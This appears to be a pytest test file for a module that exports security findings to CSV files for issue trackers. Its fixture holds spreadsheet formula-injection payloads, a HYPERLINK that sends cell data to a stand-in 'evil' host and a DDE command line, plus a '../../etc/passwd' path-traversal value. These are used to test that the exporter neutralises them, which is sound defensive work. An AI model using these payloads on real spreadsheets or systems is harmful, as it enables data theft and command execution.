import csv

import pytest

import exporters

FINDINGS = [
    {"id": "AEK-1", "title": "SQL injection — unauthenticated", "severity": "high", "issue_type": "injection",
     "file": "app.py", "line": 27, "source": "semgrep", "evidence": "db.execute(f\"... '{name}'\")",
     "why": "Dumps the users table", "fix": 'Use parameters:\ndb.execute("... ?", (name,))',
     "soc2": ["CC7.1", "CC8.1"], "iso27001": ["A.8.28"]},
    {"id": "AEK-2", "title": "Hostile evidence", "severity": "low", "issue_type": "missing-auth",
     "file": "app.py", "line": None, "source": "manual review", "evidence": '=HYPERLINK("http://evil/?"&A1)',
     "why": "+cmd|' /C calc'!A0", "fix": "@SUM(1)", "soc2": [], "iso27001": []},
]


def read(path, encoding="utf-8"):
    with open(path, newline="", encoding=encoding) as fh:
        return list(csv.reader(fh))


@pytest.mark.parametrize("system", ["none", "jira", "linear", "asana", "monday"])
def test_each_system_writes_its_files(tmp_path, system):
    paths = exporters.export(FINDINGS, str(tmp_path), system)
    names = sorted(p.split("/")[-1] for p in paths)
    expected = ["security-findings.csv"] + ([] if system == "none" else [f"security-findings-{system}.csv"])
    assert names == sorted(expected)


def test_readiness_gaps_use_their_own_file_names(tmp_path):
    paths = exporters.export(FINDINGS, str(tmp_path), "jira", base="readiness-gaps")
    assert sorted(p.split("/")[-1] for p in paths) == ["readiness-gaps-jira.csv", "readiness-gaps.csv"]


def test_invalid_inputs_are_rejected(tmp_path):
    with pytest.raises(ValueError):
        exporters.export(FINDINGS, str(tmp_path), "trello")
    with pytest.raises(ValueError):
        exporters.export(FINDINGS, str(tmp_path), "none", base="../../etc/passwd")
    with pytest.raises(ValueError):
        exporters.export([{**FINDINGS[0], "severity": "critical"}], str(tmp_path))


def test_only_the_generic_csv_has_a_bom(tmp_path):
    for system in ("jira", "linear", "asana", "monday"):
        exporters.export(FINDINGS, str(tmp_path), system)
    for f in tmp_path.glob("*.csv"):
        has_bom = f.read_bytes()[:3] == b"\xef\xbb\xbf"
        assert has_bom == (f.name == "security-findings.csv"), f.name


def test_formula_injection_is_neutralized_everywhere(tmp_path):
    for system in ("jira", "linear", "asana", "monday"):
        exporters.export(FINDINGS, str(tmp_path), system)
    for f in tmp_path.glob("*.csv"):
        for row in read(f, "utf-8-sig"):
            for cell in row:
                assert not cell.startswith(("=", "+", "-", "@")), (f.name, cell)


def test_jira_repeats_the_labels_column(tmp_path):
    exporters.export(FINDINGS, str(tmp_path), "jira")
    rows = read(tmp_path / "security-findings-jira.csv")
    assert rows[0][:4] == ["Summary", "Issue Type", "Priority", "Description"]
    assert rows[0].count("Labels") == len([v for v in rows[1][4:] if v])
    assert "iso27001-8.28" in rows[1]


def test_multiline_and_quotes_survive_the_round_trip(tmp_path):
    exporters.export(FINDINGS, str(tmp_path), "linear")
    row = read(tmp_path / "security-findings-linear.csv")[1]
    assert "\n" in row[1] and '"... ?"' in row[1]
    assert row[4] == "security,severity-high,injection,soc2-CC7.1,soc2-CC8.1,iso27001-8.28"


def test_findings_are_sorted_by_severity(tmp_path):
    exporters.export(list(reversed(FINDINGS)), str(tmp_path))
    rows = read(tmp_path / "security-findings.csv", "utf-8-sig")
    assert [r[1] for r in rows[1:]] == ["High", "Low"]
